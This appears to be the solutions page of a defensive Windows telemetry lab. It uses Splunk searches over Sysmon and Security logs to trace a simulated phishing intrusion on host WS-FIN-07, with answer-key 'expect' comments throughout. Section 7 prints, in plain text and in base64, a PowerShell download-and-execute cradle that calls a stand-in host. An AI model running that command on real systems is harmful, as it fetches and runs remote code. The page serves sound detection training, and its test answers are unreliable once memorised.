# Solutions · 02 Windows telemetry: Sysmon and the Security log

All searches: Splunk, time picker **All time**.

## 1. Inventory the Sysmon events
```spl
index=sysmon | stats count by EventID | sort EventID
```
<!-- expect: 582; 946; 939 -->

| ID | Name | Count |
|---|---|---|
| 1 | Process create | 582 |
| 3 | Network connection | 946 |
| 10 | Process access | 1 |
| 11 | File create | 293 |
| 12 | Registry key create/delete | 1 |
| 13 | Registry value set | 102 |
| 22 | DNS query | 939 |

Rare event types are interesting by themselves: there is exactly **one** process-access event (10) and
one registry-delete (12) in the whole day. In a real environment Sysmon 10 is noisy; here the
config keeps only access to `lsass.exe`, which is why a single event is worth reading.

## 2. Inventory the Windows logs
```spl
index=wineventlog | stats count by source EventID | sort source EventID
```
<!-- expect: 4624; 4688; 7045; 5001; 1102 -->

| ID | Log | Meaning |
|---|---|---|
| 4624 | Security | Successful logon (look at `LogonType`, `IpAddress`, `WorkstationName`) |
| 4625 | Security | Failed logon (`Status`/`SubStatus` say why; 0xc000006a = wrong password) |
| 4648 | Security | Logon with explicit credentials (`runas`, PsExec `-u -p`) |
| 4672 | Security | Special privileges assigned - an admin-equivalent logon |
| 4688 | Security | Process created (the built-in alternative to Sysmon 1) |
| 4698 | Security | Scheduled task created |
| 4720 | Security | User account created |
| 4728 | Security | Member added to a global security group (e.g. Domain Admins) |
| 1102 | Security | The Security log was cleared |
| 5140 | Security | Network share accessed (`\\*\ADMIN$` = remote admin) |
| 7045 | System | New service installed |
| 5001 / 5007 | Defender | Real-time protection disabled / Defender settings changed |

## 3. Baseline the hosts
```spl
index=sysmon EventID=1 | stats count by Computer | sort - count
```
<!-- expect: WS-FIN-07.meridian.local; 106 -->

```spl
index=sysmon EventID=1 | stats count dc(Image) AS distinct_images by User | sort - count
```
<!-- expect: NT AUTHORITY; SYSTEM; 333 -->

WS-FIN-07 starts the most processes (106). `NT AUTHORITY\SYSTEM` starts the most overall (333):
services, scheduled tasks and the SCCM agent all run as SYSTEM. That is why "who ran it" alone is a weak
signal - always look at the parent.

## 4. Office children
```spl
`sysmon` EventID=1 parent_process_name IN ("EXCEL.EXE", "WINWORD.EXE", "OUTLOOK.EXE")
| stats count by parent_process_name process_name
```
<!-- expect: splwow64.exe; cmd.exe -->

The normal child is `splwow64.exe` (the 64-bit print driver host - people print documents). The child
that does not belong is **cmd.exe**, started by EXCEL.EXE on **WS-FIN-07** at **09:31:40 UTC** as
**MERIDIAN\j.harlow**:

```spl
`sysmon` EventID=1 ParentImage="*\\EXCEL.EXE" Image="*\\cmd.exe"
| table _time Computer User IntegrityLevel CommandLine
```
<!-- expect: WS-FIN-07.meridian.local; j.harlow -->

## 5. Follow the tree with GUIDs
Child of the suspicious cmd.exe (a subsearch turns its `ProcessGuid` into a `ParentProcessGuid` filter):
```spl
`sysmon` EventID=1
    [ search `sysmon` EventID=1 ParentImage="*\\EXCEL.EXE" Image="*\\cmd.exe"
      | fields ProcessGuid | rename ProcessGuid AS ParentProcessGuid ]
| table _time Image CommandLine
```
<!-- expect: powershell.exe -->

Grandchildren (nest the subsearch once more):
```spl
`sysmon` EventID=1
    [ search `sysmon` EventID=1
        [ search `sysmon` EventID=1 ParentImage="*\\EXCEL.EXE" Image="*\\cmd.exe"
          | fields ProcessGuid | rename ProcessGuid AS ParentProcessGuid ]
      | fields ProcessGuid | rename ProcessGuid AS ParentProcessGuid ]
| table _time Image CommandLine
```
<!-- expect: schtasks.exe; msteamsupd.exe -->

Chain: `OUTLOOK.EXE > EXCEL.EXE > cmd.exe > powershell.exe > schtasks.exe` and
`powershell.exe > msteamsupd.exe`. PowerShell created a scheduled task and started an unknown
executable from the user's AppData folder - module 03 picks the story up from here.

## 6. Sysmon 1 vs Security 4688
```spl
`sysmon` EventID=1 Computer="WS-FIN-07*" Image="*\\powershell.exe" ParentImage="*\\cmd.exe"
| table _time User IntegrityLevel Hashes ParentCommandLine CurrentDirectory
```
<!-- expect: j.harlow; Medium; SHA256= -->

```spl
`winsec` EventID=4688 Computer="WS-FIN-07*" NewProcessName="*\\powershell.exe" ParentProcessName="*\\cmd.exe"
| table _time SubjectUserName NewProcessName ParentProcessName TokenElevationType MandatoryLabel
```
<!-- expect: j.harlow; %%1938; S-1-16-8192 -->

Sysmon adds **hashes** (MD5/SHA256/IMPHASH), the **parent command line**, the current directory,
process **GUIDs**, and the PE metadata (`OriginalFileName`, `Company`, `Description`). 4688 has only the
parent's path. 4688 shows elevation as codes: `TokenElevationType` %%1936 = full token (SYSTEM/UAC off),
%%1937 = elevated, **%%1938 = limited** (normal user), and `MandatoryLabel` **S-1-16-8192 = Medium**
integrity (S-1-16-12288 = High, S-1-16-16384 = System).

## 7. Encoded PowerShell
```spl
`sysmon` EventID=1 Image="*\\powershell.exe" (CommandLine="* -enc *" OR CommandLine="* -EncodedCommand *")
| stats count dc(Computer) AS hosts by ParentImage User
```
<!-- expect: CcmExec.exe; 144; cmd.exe; j.harlow -->

Two groups:
- `C:\Windows\CCM\CcmExec.exe` as SYSTEM: 144 runs on 6 hosts (every hour). Decoded:
  `Get-CimInstance Win32_OperatingSystem | Select-Object LastBootUpTime, FreePhysicalMemory | ConvertTo-Json`
  - an SCCM health check. **Benign.**
- `cmd.exe` as j.harlow: 1 run. Decoded:
  `IEX (New-Object Net.WebClient).DownloadString('http://files.dropzone-share.test/a.ps1')`
  - download a script from the internet and execute it in memory. **Malicious.**

Decode in PowerShell (the `-enc` value is base64 of UTF-16LE text):
```powershell
$b64 = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZgBpAGwAZQBzAC4AZAByAG8AcAB6AG8AbgBlAC0AcwBoAGEAcgBlAC4AdABlAHMAdAAvAGEALgBwAHMAMQAnACkA'
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b64))
```
In CyberChef use the recipe **From Base64** then **Decode text: UTF-16LE (1200)**. If you decode as
UTF-8 you get `I.E.X. .(.N.e.w...` - the dots are the zero bytes of UTF-16.

Lesson: "encoded PowerShell" alone is not malicious here; *who* runs it and *what it decodes to* decides.
Module 09 tunes the Sigma rule exactly this way.

## 8. Logon types
```spl
`winsec` EventID=4624 | stats count by LogonType
```
<!-- expect: 139 -->

Type 3 (network) dominates (139: file shares and domain controller Kerberos logons), then 2 (interactive)
and 7 (unlock). **Type 10 (RemoteInteractive = RDP) appears once:**
```spl
`winsec` EventID=4624 LogonType=10 | table _time Computer TargetUserName IpAddress WorkstationName
```
<!-- expect: m.reyes; WS-FIN-07.meridian.local; 10.10.20.11 -->

At 08:47:05 UTC the IT admin **m.reyes** RDP'd from WS-IT-01 (10.10.20.11) into **WS-FIN-07** (a 4672
special-privileges event goes with it). When a domain admin logs on interactively to a workstation, their
credentials stay in that machine's LSASS memory. If that workstation is compromised the same day, the
attacker can steal a domain admin's credentials. Keep this in mind for module 03.

## 9. Run keys
```spl
`sysmon` EventID=13 TargetObject="*\\CurrentVersion\\Run\\*"
| stats count values(Computer) AS hosts by Image Details
```
<!-- expect: OneDrive.exe; msteamsupd.exe -->

Six entries are `OneDrive.exe /background`, written by OneDrive itself under `AppData\Local\Microsoft\OneDrive`
on each workstation: normal. Escalate the seventh: **powershell.exe** wrote a Run value named
`TeamsUpdater` on WS-FIN-07 pointing to `C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe`
- PowerShell writing autostart entries is unusual, and the real Teams does not live in that folder.

## 10. DNS volume
```spl
`sysmon` EventID=22 | stats count dc(QueryName) AS distinct_names by Computer | sort - count
```
<!-- expect: SRV-FILE-01.meridian.local; 636 -->

**SRV-FILE-01** made 636 DNS queries for **636 different names**: every name was asked once. Normal hosts
repeat a few names (WS-FIN-07: ~186 queries, 17 names). A file server should hardly browse the internet at
all. Unique names for every query usually means the names themselves carry data (DNS tunnelling) - that is
module 03 and 05.
